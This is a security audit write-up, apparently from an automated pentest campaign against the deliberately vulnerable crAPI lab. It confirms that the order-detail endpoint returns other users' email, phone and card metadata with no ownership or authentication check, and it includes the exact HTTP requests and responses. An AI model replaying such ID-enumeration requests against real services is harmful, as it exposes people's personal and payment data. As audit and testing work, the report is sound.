# H15 Independent Audit — excessive-data-exposure

**Hypothesis**: GET `/workshop/api/shop/orders/{order_id}` returns excessive sensitive fields (payment card details, full order PII) to any authenticated caller who can address the `order_id`, beyond what is needed for order status display.

**Auditor method**: Independent live reproduction. No verifier evidence consulted. Success criterion defined before testing: if the detail response includes payment instrument fields (card number/type/expiry/owner) and/or nested user PII (email, phone) that are not required to show order status (id, product, quantity, status), the finding holds.

## Setup (own account)

1. Registered a unique user via `POST /identity/api/auth/signup`  
   - email: `auditor_h15_1785771361@test.com`  
   - number: `5785771361`
2. Logged in via `POST /identity/api/auth/login` → Bearer JWT.
3. Created an order: `POST /workshop/api/shop/orders` with `{"product_id":1,"quantity":1}` → **order id 10**.

## Test A — Own order detail (authenticated)

```http
GET /workshop/api/shop/orders/10
Authorization: Bearer <auditor JWT>
```

**HTTP 200** response (abbreviated structure, actual fields observed):

```json
{
  "order": {
    "id": 10,
    "user": {
      "email": "auditor_h15_1785771361@test.com",
      "number": "5785771361"
    },
    "product": {
      "id": 1,
      "name": "Seat",
      "price": "10.00",
      "image_url": "images/seat.svg"
    },
    "quantity": 1,
    "status": "delivered",
    "transaction_id": "e8324e85-3843-48da-8203-5b1abb98da39",
    "created_on": "2026-08-03T15:36:11.353286"
  },
  "payment": {
    "transaction_id": "e8324e85-3843-48da-8203-5b1abb98da39",
    "order_id": 10,
    "amount": 10,
    "paid_on": "2026-08-03T15:36:11.353286",
    "card_number": "XXXXXXXXXXXX4599",
    "card_owner_name": "Audit H15",
    "card_type": "MasterCard",
    "card_expiry": "12/2028",
    "currency": "USD"
  }
}
```

**Sensitive / excess fields observed on a status-style endpoint:**

| Field | Value class | Needed for order status? |
|-------|-------------|--------------------------|
| `order.status`, `order.id`, product name/qty | operational | Yes |
| `order.user.email` | PII | No (caller already knows self; worse for others) |
| `order.user.number` | PII (phone) | No |
| `order.transaction_id` | financial correlation | Debatable |
| `payment.card_number` | payment instrument (last-4) | No for status display |
| `payment.card_owner_name` | payment / identity | No |
| `payment.card_type` | payment instrument | No |
| `payment.card_expiry` | payment instrument | No |

## Test B — Another user's order (authenticated as auditor)

```http
GET /workshop/api/shop/orders/1
Authorization: Bearer <auditor JWT>
```

**HTTP 200** — full object for seed user **adam007@example.com**:

- `order.user.email`: `adam007@example.com`
- `order.user.number`: `9876895423`
- `payment.card_number`: `XXXXXXXXXXXX9541`
- `payment.card_owner_name`: `Adam`
- `payment.card_type`: `Visa`
- `payment.card_expiry`: `12/2027`

Same pattern for orders 2–5 and 9 (other users: pogba006, robot001, test, admin, etc.). Any caller who can address an `order_id` receives nested owner PII plus payment card metadata.

## Test C — Control: list endpoint does not return payment block

```http
GET /workshop/api/shop/orders/all
Authorization: Bearer <auditor JWT>
```

Returns only order serializer fields (`id`, nested `user` email/number, product, quantity, status, transaction_id, created_on). **No `payment` object.**  
The excess is specifically amplified on the **detail** path `GET /workshop/api/shop/orders/{order_id}`, which server-side enriches the response by calling the payment gateway (`/v1/payment`) and embedding the full payment payload.

## Source corroboration (independent read of workshop service)

`OrderControlView.get` in `targets/crapi/services/workshop/crapi/shop/views.py`:

- Loads order by id with **no ownership check**.
- Serializes full order via `OrderSerializer` (nested `UserSerializer` → `email`, `number`).
- Builds a payment request including user details, posts to the gateway, and returns:

  `response_data = dict(order=order_serializer.data, payment=payment)`

Gateway payment response fields (from `gateway-service`) include `card_number`, `card_owner_name`, `card_type`, `card_expiry`.

Note: `get` has no `@jwt_auth_required` decorator either (unauthenticated access also returns the same payload — observed live). Auth gap is adjacent; this audit judges the **excessive data exposure** claim, which holds even under the weaker “any authenticated caller” wording.

## Verdict

**audited-confirmed**

Independently reproduced: `GET /workshop/api/shop/orders/{order_id}` returns payment card fields and full user PII far beyond order-status needs, including for orders belonging to other users.

## Timestamp

2026-08-03 (campaign crapi-20260803-151652, round 8)
